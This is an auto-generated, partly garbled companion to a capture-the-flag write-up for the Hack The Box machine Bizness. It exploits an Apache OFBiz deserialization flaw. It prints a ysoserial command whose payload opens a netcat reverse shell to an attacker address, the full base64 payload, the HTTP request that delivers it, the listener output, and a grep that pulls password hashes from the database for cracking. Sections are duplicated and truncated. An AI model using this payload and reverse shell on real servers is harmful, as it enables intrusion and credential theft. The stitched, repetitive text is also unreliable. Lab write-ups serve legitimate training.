# Bizness

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-86146E601B6506B3`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Bizness/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Bizness/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** easy

## Description

添加 hosts 记录 尝试直接访问 bizness.htb 在页面底部发现 经过查询，发现存在 CVE-2023-49070，Apache OFBiz 的反序列化命令执行漏洞

## Concept

添加 hosts 记录 尝试直接访问 bizness.htb 在页面底部发现 经过查询，发现存在 CVE-2023-49070，Apache OFBiz 的反序列化命令执行漏洞

## Objective

Reproduce the documented solution for Bizness and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 探测 web 服务
- 探测 web 服务 (command 2)
- Apache OFBiz 反序列化漏洞利用
- Apache OFBiz 反序列化漏洞利用 (command 2)

## Tools

nmap, netcat, hashcat

## Phases

### analysis: 探测 web 服务

添加 hosts 记录 尝试直接访问 bizness.htb 在页面底部发现 经过查询，发现存在 CVE-2023-49070，Apache OFBiz 的反序列化命令执行漏洞

Documented artifact:
{target_ip} bizness.htb

### analysis: 探测 web 服务 (command 2)

添加 hosts 记录 尝试直接访问 bizness.htb 在页面底部发现 经过查询，发现存在 CVE-2023-49070，Apache OFBiz 的反序列化命令执行漏洞

Documented artifact:
Powered by Apache OFBiz

### analysis: Apache OFBiz 反序列化漏洞利用

首先，生成反序列化载荷 然后发送载荷 成功收到回连 shell

```bash
┌─[randark@randark-Parrot]─[~]
└──╼ $jdk8 -jar ./tools/ysoserial-all.jar CommonsBeanutils1 "nc {target_ip} 9999 -e /bin/bash" | base64 | tr -d "\n"
rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBhcmF0b3J0ABZMamF2YS91dGlsL0NvbXBhcmF0b3I7eHAAAAACc3IAK29yZy5hcGFjaGUuY29tbW9ucy5iZWFudXRpbHMuQmVhbkNvbXBhcmF0b3LjoYjqcyKkSAIAAkwACmNvbXBhcmF0b3JxAH4AAUwACHByb3BlcnR5dAASTGphdmEvbGFuZy9TdHJpbmc7eHBzcgA/b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmNvbXBhcmF0b3JzLkNvbXBhcmFibGVDb21wYXJhdG9y+/SZJbhusTcCAAB4cHQAEG91dHB1dFByb3BlcnRpZXN3BAAAAANzcgA6Y29tLnN1bi5vcmcuYXBhY2hlLnhhbGFuLmludGVybmFsLnhzbHRjLnRyYXguVGVtcGxhdGVzSW1wbAlXT8FurKszAwAGSQANX2luZGVudE51bWJlckkADl90cmFuc2xldEluZGV4WwAKX2J5dGVjb2Rlc3QAA1tbQlsABl9jbGFzc3QAEltMamF2YS9sYW5nL0NsYXNzO0wABV9uYW1lcQB+AARMABFfb3V0cHV0UHJvcGVydGllc3QAFkxqYXZhL3V0aWwvUHJvcGVydGllczt4cAAAAAD/////dXIAA1tbQkv9GRVnZ9s3AgAAeHAAAAACdXIAAltCrPMX+AYIVOACAAB4cAAABrbK/rq+AAAAMgA5CgADACIHADcHACUHACYBABBzZXJpYWxWZXJzaW9uVUlEAQABSgEADUNvbnN0YW50VmFsdWUFrSCT85Hd7z4BAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQASTG9jYWxWYXJpYWJsZVRhYmxlAQAEdGhpcwEAE1N0dWJUcmFuc2xldFBheWxvYWQBAAxJbm5lckNsYXNzZXMBADVMeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRTdHViVHJhbnNsZXRQYXlsb2FkOwEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEACGRvY3VtZW50AQAtTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007AQAIaGFuZGxlcnMBAEJbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApFeGNlcHRpb25zBwAnAQCmKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEACGl0ZXJhdG9yAQA1TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjsBAAdoYW5kbGVyAQBBTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApTb3VyY2VGaWxlAQAMR2FkZ2V0cy5qYXZhDAAKAAsHACgBADN5c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzJFN0dWJUcmFuc2xldFBheWxvYWQBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQAUamF2YS9pby9TZXJpYWxpemFibGUBADljb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvVHJhbnNsZXRFeGNlcHRpb24BAB95c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzAQAIPGNsaW5pdD4BABFqYXZhL2xhbmcvUnVudGltZQcAKgEACmdldFJ1bnRpbWUBABUoKUxqYXZhL2xhbmcvUnVudGltZTsMACwALQoAKwAuAQAgbmMgMTAuMTAuMTYuNDUgOTk5OSAtZSAvYmluL2Jhc2gIADABAARleGVjAQAnKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1Byb2Nlc3M7DAAyADMKACsANAEADVN0YWNrTWFwVGFibGUBAB55c29zZXJpYWwvUHduZXIxNDM1NzIyNzI4MjkyODkBACBMeXNvc2VyaWFsL1B3bmVyMTQzNTcyMjcyODI5Mjg5OwAhAAIAAwABAAQAAQAaAAUABgABAAcAAAACAAgABAABAAoACwABAAwAAAAvAAEAAQAAAAUqtwABsQAAAAIADQAAAAYAAQAAAC8ADgAAAAwAAQAAAAUADwA4AAAAAQATABQAAgAMAAAAPwAAAAMAAAABsQAAAAIADQAAAAYAAQAAADQADgAAACAAAwAAAAEADwA4AAAAAAABABUAFgABAAAAAQAXABgAAgAZAAAABAABABoAAQATABsAAgAMAAAASQAA
```

**Expected:** ┌─[randark@randark-Parrot]─[~]
└──╼ $pwncat-cs -lp 9999
[17:46:58] Welcome to pwncat 🐈!                                                                                                                                                                                            __main__.py:164
[17:47:04] received connection from {target_ip}:36750                                                                                                                                                                           bind.py:84
[17:47:09] 0.0.0.0:9999: normalizing shell path                                                                                                                                                                              manager.py:957
[17:47:14] {target_ip}:36750: registered new host w/ db                                                                                                                                                                     manager.py:957
(

### analysis: Apache OFBiz 反序列化漏洞利用 (command 2)

首先，生成反序列化载荷 然后发送载荷 成功收到回连 shell

Documented artifact:
GET /webtools/control/xmlrpc;/?USERNAME=&PASSWORD=<REDACTED_SECRET> HTTP/1.1
Host: bizness.htb
Cookie: JSESSIONID=A84EBC9D0B64EF31B1C26AC20991886B.jvm1; OFBiz.Visitor=10607
Sec-Ch-Ua: "Not_A Brand";v="8", "Chromium";v="120"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=0, i
Connection: close
Content-Length: 4153

  ProjectDiscovery
  
    
      
        
          
            test
            
              rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBhcmF0b3J0ABZMamF2YS91dGlsL0NvbXBhcmF0b3I

**Expected:** ┌─[randark@randark-Parrot]─[~]
└──╼ $pwncat-cs -lp 9999
[17:46:58] Welcome to pwncat 🐈!                                                                                                                                                                                            __main__.py:164
[17:47:04] received connection from {target_ip}:36750                                                                                                                                                                           bind.py:84
[17:47:09] 0.0.0.0:9999: normalizing shell path                                                                                                                                                                              manager.py:957
[17:47:14] {target_ip}:36750: registered new host w/ db                                                                                                                                                                     manager.py:957
(

### analysis: 提权探测

/usr/bin/mount /usr/bin/su /usr/bin/fusermount /usr/bin/sudo /usr/bin/newgrp /usr/bin/chsh /usr/bin/passwd /usr/bin/gpasswd /usr/bin/chfn /usr/bin/umount /usr/lib/openssh/ssh-keysign /usr/lib/dbus-1.0/dbus-daemon-launch-helper (remote) ofbiz@bizness:/opt/ofbiz/runtime/data/derby/ofbiz/seg0$ cat * | grep -arin -o -E '(\w+\W+){0,5}password(\W+\w+){0,5}' ...... c6850.dat:1969:htb/webtools/control/xmlrpc;/?USERNAME=&PASSWORD=<REDACTED_SECRET> c6850.dat:2086:passwordFuzz Faster U F

**Expected:** 得到一个密码
...
将 `_` 替换为 `/`，将 `-` 替换为 `+`，得到
...
base64 解码后，转为 hex，得到
...
尝试识别哈希模式
...
结合得到的密码的格式，可以猜测到这份哈希对应的 hashcat 模式为 `120`
...
## root 凭据利用
...
## root pwned

### analysis: 提权探测 (command 2)

/usr/bin/mount /usr/bin/su /usr/bin/fusermount /usr/bin/sudo /usr/bin/newgrp /usr/bin/chsh /usr/bin/passwd /usr/bin/gpasswd /usr/bin/chfn /usr/bin/umount /usr/lib/openssh/ssh-keysign /usr/lib/dbus-1.0/dbus-daemon-launch-helper (remote) ofbiz@bizness:/opt/ofbiz/runtime/data/derby/ofbiz/seg0$ cat * | grep -arin -o -E '(\w+\W+){0,5}password(\W+\w+){0,5}' ...... c6850.dat:1969:htb/webtools/control/xmlrpc;/?USERNAME=&PASSWORD=<REDACTED_SECRET> c6850.dat:2086:passwordFuzz Faster U F

Documented artifact:
## 服务的敏感数据库泄露

`/opt/ofbiz/runtime/data/derby/ofbiz/seg0` 目录下存放的是数据库信息，其中可能会存在历史记录和敏感凭据等等

进入目录后，开始搜索可能泄露的凭据

**Expected:** 得到一个密码
...
将 `_` 替换为 `/`，将 `-` 替换为 `+`，得到
...
base64 解码后，转为 hex，得到
...
尝试识别哈希模式
...
结合得到的密码的格式，可以猜测到这份哈希对应的 hashcat 模式为 `120`
...
## root 凭据利用
...
## root pwned

### analysis: 提权探测 (command 3)

/usr/bin/mount /usr/bin/su /usr/bin/fusermount /usr/bin/sudo /usr/bin/newgrp /usr/bin/chsh /usr/bin/passwd /usr/bin/gpasswd /usr/bin/chfn /usr/bin/umount /usr/lib/openssh/ssh-keysign /usr/lib/dbus-1.0/dbus-daemon-launch-helper (remote) ofbiz@bizness:/opt/ofbiz/runtime/data/derby/ofbiz/seg0$ cat * | grep -arin -o -E '(\w+\W+){0,5}password(\W+\w+){0,5}' ...... c6850.dat:1969:htb/webtools/control/xmlrpc;/?USERNAME=&PASSWORD=<REDACTED_SECRET> c6850.dat:2086:passwordFuzz Faster U F

**Expected:** 得到一个密码
...
将 `_` 替换为 `/`，将 `-` 替换为 `+`，得到
...
base64 解码后，转为 hex，得到
...
尝试识别哈希模式
...
结合得到的密码的格式，可以猜测到这份哈希对应的 hashcat 模式为 `120`
...
## root 凭据利用
...
## root pwned

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Bizness/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Bizness/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
